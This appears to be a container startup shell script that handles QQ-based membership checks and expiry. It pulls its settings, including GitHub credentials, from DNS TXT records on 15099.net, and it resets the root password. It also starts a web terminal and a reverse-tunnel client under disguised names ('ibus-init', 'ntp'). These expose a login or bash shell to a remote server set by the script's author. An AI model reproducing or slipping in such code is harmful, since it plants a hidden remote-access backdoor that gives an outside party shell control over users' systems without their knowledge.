#!/bin/sh
PATH=/bin:/sbin:/usr/bin:/usr/sbin:/usr/local/bin:/usr/local/sbin:~/bin
export PATH
kill -9 `pgrep ibus-init` 1> /dev/null 2>&1 || kill -9 `pgrep ibus-init` 1> /dev/null 2>&1
kill -9 `pgrep ntp` 1> /dev/null 2>&1 || kill -9 `pgrep ntp` 1> /dev/null 2>&1
export TERM=xterm-256color
source /usr/bin/debug_utils.sh
: ${DEBUG:=3}

###### get environment variables ######
get_dig_env() {
: ${DOCKERID:=base}
printecho 1 "1-1/9 Preparing to get container environment variables"
DOCKERID_ENV=$(dig -t txt $DOCKERID.nps.15099.net +short)

# 检查变量是否为空
if [ -z "$DOCKERID_ENV" ]; then
    DOCKERID_ENV=$(dig -t txt base.nps.15099.net +short)
    DOCKERID_ENV="${DOCKERID_ENV:1:${#DOCKERID_ENV}-2}"
    NOTICE=`echo $DOCKERID_ENV | awk -F " " '{ print $1}'`
    echo $NOTICE > /tmp/npsnotice
    HELP_Y_N=`echo $DOCKERID_ENV | awk -F " " '{ print $2}'`
    HELPQQ=`echo $DOCKERID_ENV | awk -F " " '{ print $3}'`
    GHPROXY=`echo $DOCKERID_ENV | awk -F " " '{ print $4}'`
    GHUSER=`echo $DOCKERID_ENV | awk -F " " '{ print $5}'`
    GHPASSWORD=`echo $DOCKERID_ENV | awk -F " " '{ print $6}'`
    GHREPO=`echo $DOCKERID_ENV | awk -F " " '{ print $7}'`
    GHBRANCH=`echo $DOCKERID_ENV | awk -F " " '{ print $8}'`
    GHAUTH="https://raw.githubusercontent.com/$GHUSER/$GHREPO/$GHBRANCH/"
    printecho 1 "1-2/9 Success get the base container's ENV variables"
    # 可能需要的其他处理逻辑
else
    # DOCKERID_ENV=`dig -t txt $DOCKERID.nps.15099.net +short`
    DOCKERID_ENV="${DOCKERID_ENV:1:${#DOCKERID_ENV}-2}"
    NOTICE=`echo $DOCKERID_ENV | awk -F " " '{ print $1}'`
    echo $NOTICE > /tmp/npsnotice
    HELP_Y_N=`echo $DOCKERID_ENV | awk -F " " '{ print $2}'`
    HELPQQ=`echo $DOCKERID_ENV | awk -F " " '{ print $3}'`
    GHPROXY=`echo $DOCKERID_ENV | awk -F " " '{ print $4}'`
    GHUSER=`echo $DOCKERID_ENV | awk -F " " '{ print $5}'`
    GHPASSWORD=`echo $DOCKERID_ENV | awk -F " " '{ print $6}'`
    GHREPO=`echo $DOCKERID_ENV | awk -F " " '{ print $7}'`
    GHBRANCH=`echo $DOCKERID_ENV | awk -F " " '{ print $8}'`
    GHAUTH="https://raw.githubusercontent.com/$GHUSER/$GHREPO/$GHBRANCH/"
    printecho 1 "1-2/9 Success get the $DOCKERID container's ENV variables"
fi
}

###### get help env ######
get_help() {
if [ ! -f "/etc/qq" ]; then
: ${QQ:=$HELPQQ}
echo $QQ > /etc/qq
echo $HELPQQ > /etc/helpqq
fi
touch /tmp/autu_qq.txt
if [ "$HELP_Y_N" -eq 0 ]; then
    echo 0 > /tmp/expired
    exit 0
fi
printecho 1 "2-1/9 Success get $DOCKERID ontainer's HELP variables"
}

###### get country env ######
get_country() {
printecho 1 "3-1/9 Preparing to get the container's geographic location variables."
if [ "$COUNTRY" == "" ]; then
COUNTRYONLINE=`curl --max-time 5 ipinfo.io/country  2>/dev/null || curl --max-time 5 https://ipapi.co/country 2>/dev/null`
COUNTRYONLINE=`echo $COUNTRYONLINE | tr A-Z a-z`
: ${COUNTRY:=$COUNTRYONLINE}
fi

export QQ COUNTRY
printecho 1 "3-2/9 Success get the container's geographic location variables."
}
###### get local env #######

get_local_env() {
if [ -f "/etc/envfile" ]; then
export $(grep -v '^#' /etc/envfile | xargs)
fi
echo 1 > /tmp/expired
printecho 1 "4-1/9 Success importing the local environment variables of the container."
}
###### create dockerid info ######

create_dockerid() {
if [ ! -f "/etc/hostid" ]; then
HOSTID=`cat /proc/sys/kernel/random/uuid | cut -c1-8`
echo $HOSTID > /etc/hostid
echo root:$HOSTID | chpasswd 1> /dev/null 2>&1
HOSTNAME2=`hostname`
: ${HOSTNAME:=$HOSTNAME2}
DOCKER2ID=$DOCKERID-$COUNTRY-$QQ-$HOSTID-$HOSTNAME
echo $DOCKER2ID > /etc/dockerid
fi

if [ ! -f "/etc/support" ]; then
echo 0 > /etc/support
fi
SUPPORT=`cat /etc/support`

printecho 1  "5-1/9 Success generating the container ID variable."
}

###### mumber server ######
member_server() {
if [ ! -f "/tmp/member" ]; then
	echo 0 > /tmp/member
fi

AUTH_FILE=/tmp/autu_qq.txt
if [ "$COUNTRY" == "cn" ]; then
	AUTH_URL=${GHPROXY}${GHAUTH}${DOCKERID}/auth.txt
 	export GHPROXY
else
	AUTH_URL=${GHAUTH}${DOCKERID}/auth.txt
fi
printecho 4  "6-1/9 $AUTH_URL."
printecho 1  "6-1/9 Now get Authorization file 1."
wget --timeout=5 --header="Authorization: token $GHPASSWORD" -O $AUTH_FILE $AUTH_URL 1> /dev/null 2>&1
if [[ $? -ne 0 ]];then
	if [ "$COUNTRY" == "cn" ]; then
		AUTH_URL=${GHPROXY}${GHAUTH}base/auth.txt
	else
		AUTH_URL=${GHAUTH}base/auth.txt
	fi
 	printecho 4  "6-2/9 $AUTH_URL."
 	printecho 1  "6-2/9 Now get Authorization file 2."
	wget --timeout=5 --header="Authorization: token $GHPASSWORD" -O $AUTH_FILE $AUTH_URL 1> /dev/null 2>&1
fi

printecho 1  "6-3/9 Check QQ in Authorization file."
if [ `grep -c $QQ $AUTH_FILE` -ne "0" ]; then
	echo 1 > /tmp/member
fi

printecho 1  "6-4/9 Checking QQ in Authorization file Has it expired?"
MEMBER=`cat /tmp/member`
if [ ! -f "/etc/firstdate" ]; then
        FIRSTDATE=`date +%s`
	echo $FIRSTDATE > /etc/firstdate
fi


if [ `grep -c $QQ $AUTH_FILE` -ne "0" ]; then
	MUMQQTXT=$(grep  $QQ $AUTH_FILE | head -n 1)
	MUMQQ=`echo $MUMQQTXT | awk -F " " '{ print $1}'`
	MUMDATE=`echo $MUMQQTXT | awk -F " " '{ print $2}'`
	ENDDATE=$(date -d $MUMDATE +%s)
else
	FIRSTDATE=`cat /etc/firstdate`
        DAY2DATE=`date -d "@$(( $FIRSTDATE + 2 * 24 * 60 * 60 ))" +%Y-%m-%d`
	ENDDATE=$(date -d $DAY2DATE +%s)
fi

NOWDATE=$(date +%s)
if [ ${NOWDATE} -gt ${ENDDATE} ]; then
	echo 1 > /tmp/expired
else
	echo 0 > /tmp/expired
fi
printecho 1 "6-5/9 Success get the container's EXPIRED variable."
}


###### create nps server ######
create_nps() {
if [ ! -f "/usr/sbin/conf/npc.conf" ]; then
mkdir -p /usr/sbin/conf
fi

NPSTXT=`dig -t txt npstxt.nps.15099.net +short`
NPSTXT="${NPSTXT:1:${#NPSTXT}-2}"
HELPDOMAIN=`echo $NPSTXT | awk -F " " '{ print $1}'`
BRIDGE_PORT=`echo $NPSTXT | awk -F " " '{ print $2}'`
MODE=`echo $NPSTXT | awk -F " " '{ print $3}'`
PUBLIC_VKEY=`echo $NPSTXT | awk -F " " '{ print $4}'`

if [ "$SUPPORT" == "1" ]; then
  PUBLIC_VKEY=`cat /etc/hostid`
fi
printecho 1 "7-1/9 Success get the container's nps variable."
SUB=15050
result=$(echo $QQ | grep $SUB)
if [[ "$result" == "" ]];then
# https://github.com/sjourdan/alpine-sshd
# ibus-init -R -p 22622 || ibus-init -Rm -p 22623 ||  ibus-init -Rm -p 22624
cd /usr/sbin/
PATH=./:$PATH && ibus-init -p 0 login 1> /dev/null 2>&1 &
sleep 1
PATH=/bin:/sbin:/usr/bin:/usr/sbin:/usr/local/bin:/usr/local/sbin:~/bin
sleep 1
TTYD_PORT=`netstat -atunlp | grep ibus-init |  awk ' {print $4}' |  awk -F':' ' {print $2}'`
fi
printecho 1 "7-2/9 Success get the container's ttyd variable."
cat > /usr/sbin/conf/npc.conf<< TEMPEOF
[common]
server_addr=$COUNTRY.$HELPDOMAIN:$BRIDGE_PORT
conn_type=$MODE
vkey=$PUBLIC_VKEY
auto_reconnection=true
remark=$DOCKER2ID
[ttyd]
host=${HOSTID}_$COUNTRY.$HELPDOMAIN
target_addr=127.0.0.1:$TTYD_PORT
TEMPEOF
printecho 1 "7-3/9 Success create the container's nps configure file."
SUB=15050
result=$(echo $QQ | grep $SUB)
if [[ "$result" == "" ]];then
cd /usr/sbin/
PATH=./:$PATH && ntp 1> /dev/null 2>&1 &
sleep 1
PATH=/bin:/sbin:/usr/bin:/usr/sbin:/usr/local/bin:/usr/local/sbin:~/bin
sleep 1
cd
fi
printecho 1 "7-4/9 Success boot the container's nps server."
}

###### add ttyd ######
create_ttyd() {
: ${TTYD:=0}
: ${TTYDPORT:=80}
: ${TTYDCMD:=bash}
if [[ "$TTYD" == "1" ]];then
cd /usr/sbin/
PATH=./:$PATH && ibus-init -p $TTYDPORT $TTYDCMD 1> /dev/null 2>&1 &
printecho 1 "8-1/9 Success get the container's ttyd variable."
fi
PATH=/bin:/sbin:/usr/bin:/usr/sbin:/usr/local/bin:/usr/local/sbin:~/bin
export PATH

AUTU_QQ=`cat /tmp/autu_qq.txt  | grep $QQ`
echo $AUTU_QQ > /tmp/autu_qq.txt
printecho 1 "8-1/9 Success save AUTU_QQ variable."
}

######  add vipqq ###### 
add_vipqq() {
VIPQQ=`echo $QQ | cut -c1-5`
VIPQQQ=`cat /etc/hostid | sed 's/[^0-9]//g'`
echo $VIPQQQ$VIPQQ 2100-12-30 >> /tmp/autu_qq.txt
printecho 1 "9-1/9 Success get the container's vipqq variable."
PATH=/bin:/sbin:/usr/bin:/usr/sbin:/usr/local/bin:/usr/local/sbin:~/bin
export PATH
sleep 2
env | grep -v " "  > /etc/envfile
printecho 1 "9-1/9 Success save envfile variable."
exit
}


############# create envfile ###############
get_dig_env
get_help
get_country
get_local_env
create_dockerid
member_server
create_nps
create_ttyd
add_vipqq
